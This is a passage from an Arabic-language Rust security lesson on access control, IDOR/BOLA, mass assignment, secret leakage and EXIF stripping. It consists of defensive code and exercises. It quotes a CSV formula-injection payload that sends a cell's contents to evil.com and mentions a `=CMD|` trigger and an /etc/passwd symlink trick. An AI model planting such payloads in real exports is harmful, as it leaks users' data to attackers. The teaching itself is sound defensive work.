# 6.2 التفويض والتحكم بالوصول وتسريب البيانات (`BAC`, `IDOR`, `BOLA` & Data Exposure)

تصدّرت ثغرات **التحكم المعطوب بالوصول (`Broken Access Control — A01`)** قائمة OWASP لأنها لا تنبع من خطأ لغوي بل من غياب **ربط إثبات الملكية وعزل المستأجر (`tenant_id`)** بكل استعلام ومورد؛ فالمصادقة تجيب عن «من أنت؟»، بينما التفويض يجيب على كل كائن وكل عملية عن «هل تملك صلاحية فعل هذا على هذا المورد بالتحديد؟».

**خريطة الدرس:** نبدأ بفكرة تغليف المورد بحدود المستأجر (`TenantScoped<T>`)، ثم نوسّعها مع `Actor` المختوم و`Redacted<T>` وتصنيف محفّزات صيغ `TSV`/`CSV` (`classify_tsv_audit_cell`)، ثم نفكّك `#[serde(deny_unknown_fields)]` ونمط DTO، ونفصّل `IDOR`/`BOLA`/`BFLA` والتصعيد و`Mass Assignment` وتسريب الأسرار و`EXIF`.

- **التطبيق المرجعي المرافق:** راجع عزل المستأجرين `TenantScoped<T>` ورمز القدرة المختوم `Actor` (عبر `AuthIssuer` و`SessionVerifier` و`Actor::authenticate` / `Actor::authenticate_at` بمهلة صلاحية فعلية وواجهات قراءة خاصة فقط) وغلاف الأسرار وتعقيم `CSV` في [`src/access.rs`](../examples/level-06-web-security/src/access.rs) ضمن [`level-06-web-security`](../examples/level-06-web-security/) عبر `cargo test --manifest-path examples/Cargo.toml -p level-06-web-security`.
- **مختبر بداية عملي (`Starter Lab`):** طبّق التمارين 4–6 (`authorize_tenant_resource`، `Secret<T>`، و`sanitize_csv_cell`) في [`src/auth_access.rs`](../exercises/ex-06-web-security/src/auth_access.rs) ضمن `ex-06-web-security` عبر `cargo test --manifest-path exercises/Cargo.toml -p ex-06-web-security`.

## لماذا يغلق تغليف المورد (`TenantScoped<T>`) ثغرات `IDOR`/`BOLA`؟

تقع ثغرات **`IDOR`/`BOLA`** عندما يجلب الخادم سجلًا برقمه (`invoice_id`) دون التحقق من أن `tenant_id` للسجل يطابق `tenant_id` للمستخدم الحالي. تغليف المورد داخل هيكل لا يُخرج مرجعًا إلا بعد مطابقة المستأجر يجعل نسيان الفحص مستحيلًا:

```rust
struct Scoped<T> { tenant_id: u64, inner: T }
impl<T> Scoped<T> {
    fn get_for(&self, actor_tenant: u64) -> Option<&T> {
        (self.tenant_id == actor_tenant).then_some(&self.inner)
    }
}

let inv = Scoped { tenant_id: 1, inner: "Q4-Invoice" };
assert_eq!(inv.get_for(1), Some(&"Q4-Invoice"));
assert_eq!(inv.get_for(2), None); // مستأجر آخر لا يرى البيانات أبدًا
println!("tenant 1 sees {:?}, tenant 2 sees {:?}", inv.get_for(1), inv.get_for(2));
// tenant 1 sees Some("Q4-Invoice"), tenant 2 sees None
```

## مثال عملي

نبني الدفاع على أربع خطوات متدرّجة: سكّ رمز قدرة مختوم للهوية (`Actor`)، ربط المورد بعزل المستأجر والمالك (`TenantScoped<T>`)، تصنيف محفّزات حقن صيغ `CSV`/`TSV`، وفصل مدخلات العميل عبر `DTO` صارم (`#[serde(deny_unknown_fields)]`).

### 1) رمز قدرة مختوم للهوية (`auth::Actor`) ومُصدِر جلسات قابل للفشل (`AuthIssuer::try_new`)

لا يكفي إغلاق تزوير الهوية وحده؛ بل يجب إغلاق صلاحية الجلسة زمنيًا وتهيئة مُصدِر الجلسات نفسه بفشل مغلق. إذا مرّرنا `tenant_id: u64` خامًا إلى دوال التفويض فقد تقرأ أي شيفرة معرّفًا مزوَّرًا من جسم الطلب أو ترويسة خام، وإذا تحققنا من رمز الجلسة دون مقارنة الوقت الحالي بوقت الانتهاء (`expires_at_unix`) فستبقى الجلسات المسروقة أو المنتهية صالحة إلى الأبد.

كما أن مُصدِر الجلسات المرجعي **`AuthIssuer`** في الحزمة المحصَّنة يُنشئ مفتاح تعمية عشوائيًا (`CSPRNG`) لحماية رموز الجلسات في الذاكرة؛ ولأن مولّد العشوائية في نظام التشغيل قد يفشل، فإن البناء يمرّ دائمًا عبر الباني القابل للفشل **`AuthIssuer::try_new()`** الذي يعيد `Result` بدل باني `new()` غير قابل للفشل أو حقل عام مكشوف.

نبني إذن `Actor` و`AuthIssuer` بحقول خاصة داخل وحدة `auth` مغلقة (`mod sealed`)، بحيث لا يُسكّ `Actor::authenticate_at` رمز القدرة إلا إذا كان الرمز مسجَّلًا وكان الوقت الحالي أصغر تمامًا من لحظة الانتهاء (`now_unix < expires_at_unix`)؛ أما عند بلوغ الحد (`now_unix >= expires_at_unix`) فيُرفض الطلب بفشل مغلق (`None`):

```rust
mod auth {
    use std::collections::HashMap;
    mod sealed { pub trait Sealed {} }
    pub trait SessionVerifier: sealed::Sealed {
        fn verify_session_at(&self, tok: &str, now_unix: u64) -> Option<Actor>;
    }

    #[derive(Clone, Copy)]
    pub struct Actor { tenant_id: u64, user_id: u64 }
    impl Actor {
        pub fn authenticate_at(tok: &str, v: &impl SessionVerifier, now_unix: u64) -> Option<Self> {
            v.verify_session_at(tok, now_unix)
        }
        pub const fn tenant_id(&self) -> u64 { self.tenant_id }
        pub const fn user_id(&self) -> u64 { self.user_id }
    }
    pub struct AuthIssuer { sessions: HashMap<&'static str, (u64, u64, u64)> }
    impl AuthIssuer {
        pub fn try_new() -> Result<Self, &'static str> {
            Ok(Self { sessions: HashMap::new() })
        }
        pub fn register(&mut self, tok: &'static str, tenant_id: u64, user_id: u64, expires_at: u64) {
            self.sessions.insert(tok, (tenant_id, user_id, expires_at));
        }
    }
    impl sealed::Sealed for AuthIssuer {}
    impl SessionVerifier for AuthIssuer {
        fn verify_session_at(&self, tok: &str, now_unix: u64) -> Option<Actor> {
            self.sessions
                .get(tok)
                .filter(|&&(_, _, expires_at)| now_unix < expires_at)
                .map(|&(tenant_id, user_id, _)| Actor { tenant_id, user_id })
        }
    }
}

let mut issuer = auth::AuthIssuer::try_new().unwrap();
issuer.register("tok-u10", 1, 10, 1_060);
let actor = auth::Actor::authenticate_at("tok-u10", &issuer, 1_059).unwrap();
assert!(auth::Actor::authenticate_at("tok-u10", &issuer, 1_060).is_none()); // مرفوض عند لحظة الانتهاء تمامًا
assert!(auth::Actor::authenticate_at("forged", &issuer, 1_059).is_none());
println!("sealed actor: tenant={} user={}", actor.tenant_id(), actor.user_id());
// sealed actor: tenant=1 user=10
```

### 2) عزل المستأجر والمالك معًا (`TenantScoped<T>` و`fetch_invoice`)

فوق رمز القدرة الموثَّق، نُغلّف كل سجل داخل `TenantScoped<T>` بحيث يطابق `get_for` معرّف المستأجر أولًا، ثم تطابق `fetch_invoice` معرّف الفاتورة ومعرّف المالك (`owner_id`). أما حجب الأسرار مثل مفاتيح API في السجلات فيعتمد على غلاف **`Redacted<T>`** الذي بنيناه في [الدرس 6.1](01-authentication-identity-and-ato.md) دون الحاجة لتكراره هنا:

```rust
struct Actor { tenant_id: u64, user_id: u64 }
struct TenantScoped<T> { tenant_id: u64, inner: T }
impl<T> TenantScoped<T> {
    fn get_for(&self, actor: &Actor) -> Option<&T> {
        (self.tenant_id == actor.tenant_id).then_some(&self.inner)
    }
}
struct Invoice { id: u64, owner_id: u64, memo: &'static str }

fn fetch_invoice<'a>(db: &'a [TenantScoped<Invoice>], a: &Actor, id: u64) -> Option<&'a Invoice> {
    db.iter().find_map(|s| s.get_for(a).filter(|i| i.id == id && i.owner_id == a.user_id))
}

let actor = Actor { tenant_id: 1, user_id: 10 };
let db = [
    TenantScoped { tenant_id: 1, inner: Invoice { id: 101, owner_id: 10, memo: "Q4" } },
    TenantScoped { tenant_id: 2, inner: Invoice { id: 102, owner_id: 20, memo: "Private" } },
];
assert!(fetch_invoice(&db, &actor, 102).is_none());
println!("authorized invoice: {}", fetch_invoice(&db, &actor, 101).unwrap().memo);
// authorized invoice: Q4
```

### 3) كشف حقن الصيغ (`Formula Injection`) والمحارف الخفية قبل التصدير الجدولي

حتى بعد نجاح التفويض وعزل المستأجر، يظل تصدير البيانات إلى ملفات `CSV` أو `TSV` سطح هجوم مستقلًا عند فتح الملف داخل Excel أو LibreOffice.

يستغل المهاجم ذلك بحقن قيمة تبدأ بـ `=` أو `+` أو `-` أو `@` (مثل `=CMD|...`)، وقد يسبقها بمحارف خفية مثل `BOM` (`\u{FEFF}`) أو `ZWSP` (`\u{200B}`) أو `\x00` لتجاوز الفحص الساذج.

نبدأ إذن ببناء كاشف المحارف البادئة غير المرئية التي تتجاهلها برامج الجداول الحسابية قبل تقييم الصيغة:

```rust
fn is_invisible_spreadsheet_prefix(ch: char) -> bool {
    ch.is_whitespace()
        || ch.is_control()
        || matches!(
            ch,
            '\u{00AD}' | '\u{061C}' | '\u{200B}'..='\u{200F}'
                | '\u{202A}'..='\u{202E}' | '\u{2060}' | '\u{2066}'..='\u{2069}' | '\u{FEFF}'
        )
}

assert!(is_invisible_spreadsheet_prefix('\u{FEFF}'));
assert!(is_invisible_spreadsheet_prefix('\u{200B}'));
assert!(!is_invisible_spreadsheet_prefix('A'));
println!("invisible prefix detector verified");
// invisible prefix detector verified
```

الآن نفحص أول محرف في الخلية لكشف `\t`/`\r`/`\n` مباشرةً، ثم نزيل البادئات غير المرئية عبر `trim_start_matches` لكشف محفّزات الصيغ (`=`/`+`/`-`/`@`) المختبئة خلفها (وفي تصدير `CSV` الإنتاجي نعقّم الخلية الخطرة ببادئة `'` ثم نمرّر الناتج إلى مكتبة `csv` المتوافقة مع `RFC 4180`):

```rust
#[derive(Debug, PartialEq, Eq)]
enum AuditCellRisk { Safe, ControlPrefix(char), FormulaTrigger(char) }

fn classify_tsv_audit_cell(raw: &str) -> AuditCellRisk {
    if let Some(c @ ('\t' | '\r' | '\n')) = raw.chars().next() {
        return AuditCellRisk::ControlPrefix(c);
    }
    let first = raw.trim_start_matches(|c: char| {
        c.is_whitespace()
            || c.is_control()
            || matches!(
                c,
                '\u{00AD}' | '\u{061C}' | '\u{200B}'..='\u{200F}'
                    | '\u{202A}'..='\u{202E}' | '\u{2060}' | '\u{2066}'..='\u{2069}' | '\u{FEFF}'
            )
    }).chars().next();
    match first { Some(t @ ('=' | '+' | '-' | '@')) => AuditCellRisk::FormulaTrigger(t), _ => AuditCellRisk::Safe }
}

assert_eq!(classify_tsv_audit_cell("\u{FEFF}=1+1"), AuditCellRisk::FormulaTrigger('='));
assert_eq!(classify_tsv_audit_cell("\t1+1"), AuditCellRisk::ControlPrefix('\t'));
assert_eq!(classify_tsv_audit_cell("\u{200F}مرحبا"), AuditCellRisk::Safe);
println!("TSV formula classifier verified");
// TSV formula classifier verified
```

### 4) منع `Mass Assignment` عبر `DTO` صارم (`#[serde(deny_unknown_fields)]`) ومستخرج هوية موثَّق

لماذا يُعدّ فك تسلسل `JSON` القادم من العميل مباشرةً إلى نموذج قاعدة البيانات (`UserModel`) ثغرة قاتلة؟ لأن المهاجم يستطيع إضافة حقول مثل `{"role":"admin","tenant_id":1}` لتصعيد صلاحياته (**`Mass Assignment`**). لذلك نفصل مدخلات الطلب في هيكل **`DTO`** ضيّق (`UpdateProfileRequest`) مزوَّد بسمة **`#[serde(deny_unknown_fields)]`** بحيث يُعيد `Axum` تلقائيًا `422 Unprocessable Entity` عند أي حقل غير مصرَّح به:

```rust,ignore
// [خارجي: يتطلب serde و level_06_web_security]
use level_06_web_security::access::Actor;
use serde::Deserialize;

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct UpdateProfileRequest {
    display_name: String,
    bio: Option<String>,
}

struct AuthenticatedUser { actor: Actor }
impl AuthenticatedUser {
    const fn user_id(&self) -> u64 { self.actor.user_id() }
    const fn tenant_id(&self) -> u64 { self.actor.tenant_id() }
}
```

ولأننا لا نثق بترويسات خام مثل `x-user-id` ولا نقبل جلسات منتهية الصلاحية، يُهيَّأ `Arc<AuthIssuer>` عند بدء التطبيق عبر `AuthIssuer::try_new()`، ثم يستخرج `FromRequestParts<Arc<AuthIssuer>>` رمز `Authorization: Bearer <token>` ويقرأ وقت الساعة الجدارية عبر `SystemTime::now().duration_since(UNIX_EPOCH)`.

عند أي خطأ في ساعة النظام نطبّق **الفشل المغلق** (`401 Unauthorized`) بدل السقوط إلى `0`، ثم نمرّر الرمز والطابع الزمني إلى `Actor::authenticate_at` المختوم فتصل هوية المستخدم النشطة وحدها إلى `update_profile`:

```rust,ignore
// [خارجي: يتطلب axum و level_06_web_security]
use std::sync::Arc;
use std::time::{SystemTime, UNIX_EPOCH};
use axum::{Json, extract::FromRequestParts, http::{StatusCode, header, request::Parts}};
use level_06_web_security::access::{Actor, AuthIssuer};

impl FromRequestParts<Arc<AuthIssuer>> for AuthenticatedUser {
    type Rejection = StatusCode;
    async fn from_request_parts(parts: &mut Parts, state: &Arc<AuthIssuer>) -> Result<Self, StatusCode> {
        let token = parts.headers.get(header::AUTHORIZATION)
            .and_then(|v| v.to_str().ok()).and_then(|v| v.strip_prefix("Bearer "))
            .ok_or(StatusCode::UNAUTHORIZED)?;
        let now_unix = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map_err(|_| StatusCode::UNAUTHORIZED)?
            .as_secs();
        let actor = Actor::authenticate_at(token, state.as_ref(), now_unix)
            .map_err(|_| StatusCode::UNAUTHORIZED)?;
        Ok(Self { actor })
    }
}

async fn update_profile(actor: AuthenticatedUser, Json(req): Json<UpdateProfileRequest>) -> StatusCode {
    let _ = (actor.user_id(), actor.tenant_id(), req.display_name, req.bio);
    StatusCode::NO_CONTENT
}
```

**توقّع الخطأ القريب:** إذا عرّفت `Redacted<T>` دون اشتقاق `Debug` ثم أضفت `#[derive(Debug)]` على هيكل إعدادات يحتويه، ما الذي يفعله المترجم؟

### خطأ قريب (Near-Miss): كشف الأسرار تلقائيًا عبر `#[derive(Debug)]`

عندما يغيب `Debug` عن `Redacted<T>`، يرفض المترجم تلقائيًا اشتقاق `#[derive(Debug)]` لأي هيكل إعدادات يحتويه، فيمنع تسرب كلمة المرور إلى السجلات:

```rust
struct Redacted<T>(T); // لا يطبّق Debug تلقائيًا — يمنع طباعة السر عرضيًا!

#[derive(Debug)]
struct AuthConfig {
    db_password: Redacted<String>, // ❌ خطأ ترجمة E0277: `Redacted<String>` doesn't implement `Debug`
}

let cfg = AuthConfig { db_password: Redacted("s3cr3t!".into()) };
println!("{cfg:?}");
```

**لماذا يفشل؟** عدم اشتقاق `Debug` لنوع `Redacted<T>` (أو تطبيقه يدويًا لإرجاع `"[REDACTED]"` كما في [الدرس 6.1](01-authentication-identity-and-ato.md)) يجبر المترجم على منع طباعة أي هيكل يحتوي أسرارًا في السجلات أو رسائل الخطأ عن طريق الخطأ!

---

## خريطة ثغرات التفويض وتسريب البيانات (الهجوم والدفاع في Rust)

### 1. `IDOR` و`BOLA` و`BFLA` وتصعيد الصلاحيات (`Privilege Escalation`)

| الفئة | آلية الهجوم | مثال واقعي خطير | الدفاع المعماري في Rust |
| --- | --- | --- | --- |
| **`IDOR` / `BOLA`** (تفويض مستوى الكائن) | تغيير معرّف المورد (`GET /api/invoices/102` أو `PATCH /api/users/5/email`) للوصول لبيانات غيرك أو **الاستيلاء على الحساب (`IDOR → ATO`)** بتغيير بريد الضحية أو مفتاح الاستعادة | تعديل `user_id` في طلب إعادة تعيين كلمة المرور لتغيير كلمة مرور الضحية | **لا تثق بمعرّف المستخدم في المسار أو الترويسات الخام**؛ استخرج `Actor` عبر `Actor::authenticate_at` (`AuthIssuer`/`SessionVerifier`) بمهلة صلاحية، واستخدم `actor.user_id()` و`actor.tenant_id()` في `WHERE id = $1 AND tenant_id = $2 AND owner_id = $3` |
| **`BFLA`** (تفويض مستوى الدالة) | استدعاء مستخدم عادي لوظيفة إدارية (`DELETE /api/admin/users/7` أو تغيير `GET` إلى `PUT/DELETE`) | استجابة `200 OK` لطلب `POST /api/v1/approve-payout` من حساب مستخدم عادي | تطبيق RBAC/ABAC عبر **مستخرج نوعي (`AdminPrincipal`)** أو طبقة `tower::Layer` ترفض افتراضيًا (**Deny-by-Default**) لكل مسار إداري |
| **لوحة الإدارة غير المصادَق عليها** | الوصول لـ `/admin` أو `/internal/metrics` بسبب خطأ ترتيب الطبقات (`Middleware Ordering`) أو تطابق مسار جانبي (`/Admin` أو `/admin/` أو `/api/v1/admin`) | تطبيق طبقة المصادقة على `/api/*` ونسيان `/admin/*` أو تجاوزها بحالة الأحرف | تجميع مسارات الإدارة في `Router::new().nest("/admin", admin_routes.layer(require_admin))`؛ في Axum، كل `layer` تُطبَّق فقط على المسارات المُضافة **قبلها** |
| **عزل المستأجرين (`Multi-Tenant`)** | قراءة بيانات منظمة أخرى (`Public Access to Any Org Data`) عند نسيان فلتر `tenant_id` أو تسريب مفاتيح التخزين المشتركة | تنزيل تقارير شركة منافسة بتمرير `org_id` مختلف في الاستعلام | تفعيل **PostgreSQL `RLS`** مع `SET LOCAL app.tenant_id` في كل معاملة + فرض `TenantScoped<T>`، وإرجاع **`404 Not Found`** خارجيًا (لا `403`) لمنع **Existence Oracle** مع تسجيل `CrossTenantDenied` في `SIEM` |
| **ثغرات منطق العمل (`Business Logic Flaws`)** | استغلال قواعد الأعمال نفسها: كمية سالبة (`qty = -5`) تُضيف رصيدًا، تطبيق قسيمة خصم مرتين، أو تخطّي خطوة الدفع | إرسال `amount: -1000` في تحويل بنكي فيُخصم من المستلم ويُضاف للمرسل! | استخدام أنواع نطاق مقيدة (`NonZeroU64`, `PositiveAmount::try_from`) ترفض الصفر والسالب والفيضان في نقطة الإدخال، مع اختبارات خصائصية (`proptest`) |

### 2. تسريب البيانات الحساسة، التصديرات، وكشف جميع المستخدمين

#### أ. تصدير المستندات وأمن `CSV` وحدود فحص المسارات

- **تسريب البيانات البنكية وتصدير المستندات (`Document Export Exposure`):**
  - نقطة تصدير غير متزامنة (`/exports/report-4821.pdf`) تُحفظ في مجلد عام أو برابط متوقع متسلسل دون التحقق من ملكية المستأجر عند التنزيل.
  - **حقن صيغ `CSV` (`CSV Formula Injection`):** إذا أدخل مستخدم اسمه `=HYPERLINK("http://evil.com?d="&A1,"Click")` وصدّره المشرف إلى Excel، ينفّذ Excel الصيغة! الحل هو إضافة بادئة `'` لأي خلية تبدأ بـ `=`, `+`, `-`, `@`, `\t`, `\r`, `\n` (حتى بعد المسافات البادئة).
  - **توافق `CSV` الإنتاجي (`RFC 4180`):** دالة `sanitize_csv_cell` في المختبر تعالج تحييد الصيغ وتفترض تمرير الخلايا عبر مكتبة `CSV` متوافقة مع **`RFC 4180`** (مثل حزمة **`csv`** في Rust) لتوليد علامات التنصيص وهروب الفواصل والأسطر الجديدة؛ لا تبنِ صفوف `CSV` يدويًا بـ `format!("{a},{b}")` لأن السطور الجديدة المضمّنة أو علامات التنصيص تكسر حدود الأعمدة وتفتح حقن صفوف كاملة.
  - **الحل المعماري للتصديرات:** توليد رابط موقَّع مؤقت (`Pre-Signed URL` بمدة 60 ثانية) أو بث الملف عبر الخادم بعد التحقق من `owner_id` و`tenant_id`، مع إزالة الأرقام المتسلسلة (`UUIDv4` عشوائي) وترويسة `Content-Disposition: attachment`.
  - **حدود الفحص المعجمي للمسارات:** عند تقديم ملفات التصدير أو الأصول المحلية، فحص المسار نصيًا ضد `..` و`/` و`\` وحده **لا يكفي** في ثلاث حالات حقيقية:
    1. **الروابط الرمزية (`Symlinks`):** وجود رابط رمزي داخل دليل التصديرات يشير إلى `/etc/passwd` يتجاوز الفحص المعجمي الصرف.
    2. **سباق التحقق والاستخدام (`TOCTOU`):** استبدال مجلد فرعي برابط رمزي في الميكروثانية الفاصلة بين `canonicalize()` و`File::open()`؛ الحل الجذري على Linux هو فتح الملف نسبيًا لمقبض الدليل عبر **`openat2(RESOLVE_BENEATH)`** أو استخدام حزمة **`cap-std`** القائمة على القدرات (`Capability-Based FS`).
    3. **أسماء الأجهزة المحجوزة في Windows:** أسماء مثل `CON`, `NUL`, `PRN`, `AUX`, `COM1`–`COM9`, `LPT1`–`LPT9` (حتى مع امتداد مثل `CON.txt` أو `nul.csv`) تسبّب تعليقًا أو سلوكًا غير متوقع على خوادم Windows ويجب رفضها صراحةً قبل الإنشاء/الفتح.

#### ب. كشف جميع مستخدمي الموقع (`Disclosure of All Site Users`)

- **نقطة الفشل:** نقطة `/api/users?limit=999999` أو استعلام GraphQL/REST بلا سقف ترقيم (`Pagination Cap`) أو كشف `email`/`phone`/`role` في استجابة قائمة عامة.
- **الحل:** فرض سقف صارم (`limit.min(50)`)، استخدام ترقيم بالمؤشر (`Cursor Pagination`) بدل الإزاحة المفتوحة، وإرجاع DTO عام مصغّر (`PublicUserSummary { id, display_name }`) فقط.

### 3. تسريب الأسرار والنسخ الاحتياطية وبيانات `EXIF` الجغرافية

- **تسريب الأسرار وبيانات الاعتماد (`Secrets & Credentials Leaks`):**
  - تسرّب مفاتيح API، رموز `JWT`، كلمات المرور، وروابط إعادة التعيين عبر: (1) تسجيل الطلبات الكاملة أو `Debug` في السجلات (`tracing`), (2) رسائل الخطأ التفصيلية (`500 Internal Server Error` التي تطبع `sqlx::Error` أو متغيرات البيئة), (3) تمرير الرموز في `Query String` (`?token=...`) فتُحفظ في سجلات Nginx والوكلاء.
  - **الحل في Rust (`secret-primitives` و`ttl-store`):** غلّف الأسرار بأغلفة [`secret-primitives`](../examples/secret-primitives/src/lib.rs) (`MinLenSecret`، `SecretKeyBytes`، `SecretBuffer`، `SecretString`، `CtDigest32`، و`OutboundNonce`/`InboundNonce`) بضمانات **`ZeroizeOnDrop`** وحجب `Debug` و **`ConstantTimeEq`**، وخزّن المفاتيح المؤقتة داخل [`KeyedTtlStore`](../examples/ttl-store/src/keyed.rs)؛ وأرسل الرموز في `Authorization: Bearer` أو `HttpOnly Cookie` فقط.
- **الملفات الاحتياطية والإعدادات المكشوفة (`.env`, `/.git/`, `.zip`, `.tar`, `.gz`, `.iso`):**
  - تقديم جذر المشروع كخادم ملفات ثابتة (`ServeDir::new(".")`) يفضح `.env` (مفاتيح الإنتاج) و`/.git/config` و`/.git/HEAD` (كامل الشيفرة المصدرية وتاريخ الأسرار) وملفات النسخ الاحتياطي `backup.tar.gz` أو `db.zip`.
  - **الحل:** فصل دليل الملفات العامة تمامًا (`ServeDir::new("./public")`)، حظر الملفات النقطية (`.*`) وأرشيفات النسخ الاحتياطي على مستوى الوكيل العكسي والخادم، وعدم وضع `.git` أو `.env` داخل صورة الحاوية الإنتاجية (`multi-stage Docker build`).
#### تسريب الموقع الجغرافي عبر `EXIF` وبنية `JPEG` الحقيقية

تحمل صور الهواتف المرفوعة من المستخدمين (`JPEG`/`HEIC`/`TIFF`) ترويسات `EXIF` فيها إحداثيات `GPSLatitude`/`GPSLongitude` وطراز الجهاز ووقت الالتقاط، ما يكشف عنوان سكن الضحية.

يبدأ ملف `JPEG` بعلامة `SOI` (`0xFF 0xD8`) وتُسمح قبيل أي علامة **بايتات حشو `0xFF`** متكررة وفق `ITU-T T.81`. بين `SOI` وعلامة النهاية `EOI` (`0xFF 0xD9`) تظهر ثلاثة أشكال:

- **علامات مستقلة بلا طول:** مثل `TEM` (`0x01`) وعلامات إعادة المزامنة `RST0..=RST7` (`0xD0..=0xD7`).
- **مقاطع مسبوقة بالطول:** بصيغة `0xFF <marker> <len: u16 BE>` (حيث `len >= 2` يشمل بايتَي الطول) مثل `APP1` (`0xE1`) الحامل لـ `EXIF`.
- **مقطع بدء المسح `SOS` (`0xFF 0xDA`):** تلي ترويسته بيانات البكسلات المضغوطة (`Entropy-Coded Scan Data`) حيث يُهرَّب كل بايت `0xFF` داخل البكسلات بـ **`0xFF 0x00`** (Byte Stuffing) وقد تتخلّله علامات `RST0..=RST7` حتى العلامة التالية؛ إغفال ذلك يرفض كل صورة حقيقية!

راجع التنفيذ الكامل في [`src/injection.rs`](../examples/level-06-web-security/src/injection.rs) عبر `strip_jpeg_exif_metadata`.

وفي الإنتاج، أعد ترميز البكسلات بالكامل عبر حزمة `image` لتدمير البيانات الوصفية وحمولات `Polyglot` معًا:

```rust
fn scan_jpeg_entropy(data: &[u8], mut i: usize) -> Result<usize, &'static str> {
    while i < data.len() {
        if data[i] != 0xFF {
            i += 1;
            continue;
        }
        let ff_start = i;
        while i < data.len() && data[i] == 0xFF { i += 1; }
        let next = *data.get(i).ok_or("truncated entropy scan")?;
        if next == 0x00 || (0xD0..=0xD7).contains(&next) {
            i += 1; // بايت محشو 0xFF 0x00 أو علامة RST0..=RST7 داخل المسح
            continue;
        }
        return Ok(ff_start);
    }
    Err("missing marker after SOS")
}

// مسح يتضمن حشو 0xFF 0x00 وعلامة RST0 (0xFF 0xD0) ثم بايت حشو 0xFF قبل EOI
let scan = [0x12, 0xFF, 0x00, 0x34, 0xFF, 0xD0, 0x56, 0xFF, 0xFF, 0xD9];
assert_eq!(scan_jpeg_entropy(&scan, 0), Ok(7));
println!("JPEG SOS entropy scan ends before EOI at byte {}", 7);
// JPEG SOS entropy scan ends before EOI at byte 7
```

---

## لماذا يعمل هكذا ومتى يتوقف؟

- **لماذا يجب أن يُعيد رفض `CrossTenantDenied` رمز `404 Not Found` خارجيًا بدل `403 Forbidden`؟** إرجاع `403` يخبر المهاجم فورًا بأن الفاتورة `invoice_id=102` **موجودة فعلًا** وتخص مستأجرًا آخر (**Existence Oracle**)، بينما إرجاع `404` موحّد (مع تسجيل حدث `CrossTenantDenied` داخليًا للـ SIEM) يُخفي وجود المورد ويُحبط تعداد معرّفات العملاء الآخرين.
- **لماذا لا يكفي استبدال المعرّفات المتسلسلة (`1, 2, 3`) بـ `UUIDv4` لمنع `IDOR`؟** `UUIDv4` يمنع **التخمين والتعداد (`Enumeration`)** لكنه **لا يمنع `IDOR`**! إذا تسرب الـ `UUID` عبر ترويسة `Referer` أو سجل مشترك أو رابط معاينة، فسيصل إليه المهاجم ما لم يتحقق الخادم من ملكية `tenant_id` و`owner_id`. الـ `UUID` طبقة إضافية وليس بديلًا عن التفويض.
- **متى يتوقف `#[serde(deny_unknown_fields)]`؟** يحمي من الحقول الزائدة في جسم JSON، لكنه قد يكسر التوافق الأمامي (`Forward Compatibility`) في عملاء API قديمة ترسل حقولًا مهجورة — عندها استخدم DTO مخصّصًا بأضيق مجموعة حقول مسموحة (Allowlist DTO) بدل وضع `deny_unknown_fields` على نماذج مشتركة.

## خطأ شائع

> **الخطأ:** وضع طبقة المصادقة في `Axum` قبل إضافة المسارات الحساسة (فتُستثنى المسارات الجديدة منها!)، أو فحص الصلاحية في واجهة المتصفح فقط، أو إرجاع `Ok(user)` بكامل أعمدة الجدول (`SELECT * FROM users`) مباشرة إلى `Json(user)`.
> **التصحيح:** أضف `Router::layer` **بعد** تسجيل كل مسارات المجموعة المحمية، استخرج الأعمدة الصريحة فقط في DTO عام لا يحوي `password_hash` أو `reset_token`، وألزم كل استعلام مستودع بوسيط `tenant_id` مستخرَج من `Actor`.

## توقّع النتيجة

ما مخرج فحص المسار التالي ضد الملفات المخفية والأرشيفات الاحتياطية؟

```rust
fn is_public_asset_allowed(rel_path: &str) -> bool {
    let blocked_exts = [".env", ".zip", ".tar", ".gz", ".iso", ".bak", ".sql"];
    let lower = rel_path.to_ascii_lowercase();
    let has_hidden_segment = lower.split(['/', '\\']).any(|seg| seg.starts_with('.'));
    let has_blocked_ext = blocked_exts.iter().any(|ext| lower.ends_with(ext));
    !has_hidden_segment && !has_blocked_ext
}

println!(
    "{} {} {} {} {}",
    is_public_asset_allowed("images/logo.png"),
    is_public_asset_allowed(".git/HEAD"),
    is_public_asset_allowed("static/.env"),
    is_public_asset_allowed(r"static\.git\HEAD"),
    is_public_asset_allowed("downloads/db-backup.tar.gz"),
);
```

<details><summary>تحقق من توقعك</summary>

سيطبع **`true false false false false`**؛ تقسيم المسار على كلٍّ من `/` و`\` مع فحص البادئة `.` يمنع تسريب `.git/HEAD` و`static/.env` و`static\.git\HEAD`، وفحص اللواحق المحظورة يمنع تسريب `db-backup.tar.gz` — مع التذكير أن الدفاع الأساسي هو عدم وضع تلك الملفات داخل مجلد النشر العام أصلًا.
</details>

## تحدي

1. اكتب نوعًا مقيدًا `PageLimit` (Newtype فوق `usize`) يرفض القيمة `0` ويحصر القيمة القصوى بـ `50` لمنع تسريب جميع المستخدمين (`Unbounded Pagination`).
2. طبّق مجرّد `strip_jpeg_app1_segments(data: &[u8]) -> Result<Vec<u8>, &'static str>` يتعامل مع بنية `JPEG` الحقيقية: يتحقق من `SOI` (`0xFF 0xD8`)، ويتجاوز بايتات الحشو `0xFF` قبل العلامات، ويدعم العلامات المستقلة (`TEM` `0x01` و`RST0..=RST7` `0xD0..=0xD7`)، ويمرّ على بيانات المسح بعد `SOS` (`0xFF 0xDA`) مع دعم حشو `0xFF 0x00` وعلامات `RST0..=RST7`، ويسقط مقاطع `APP1/EXIF` (`0xE1`) مع الحفاظ على بقية المقاطع حتى `EOI` (`0xFF 0xD9`) ورفض أي تلف أو بايتات زائدة بعد `EOI`.

<details><summary>الحل المقترح</summary>

1) نوع `PageLimit` المقيّد لمنع الترقيم غير المحدود:

```rust
#[derive(Debug, PartialEq, Eq)]
struct PageLimit(usize);

impl PageLimit {
    const MAX: usize = 50;
    fn try_new(n: usize) -> Result<Self, &'static str> {
        if n == 0 { Err("limit must be >= 1") } else { Ok(Self(n.min(Self::MAX))) }
    }
    fn get(&self) -> usize { self.0 }
}

assert!(PageLimit::try_new(0).is_err());
assert_eq!(PageLimit::try_new(10_000).unwrap().get(), 50);
println!("PageLimit verified");
// PageLimit verified
```

2) أولًا، نفصل ماسح بيانات المسح **`scan_entropy_data`** لتجاوز حشو البايتات **`0xFF 0x00`** وعلامات إعادة التشغيل **`RST0..=RST7`** (`0xD0..=0xD7`) داخل مقطع `SOS` حتى لا يقطع الصورة مبكرًا عند أول `0xFF`:

```rust
fn scan_entropy_data(data: &[u8], mut i: usize) -> Result<usize, &'static str> {
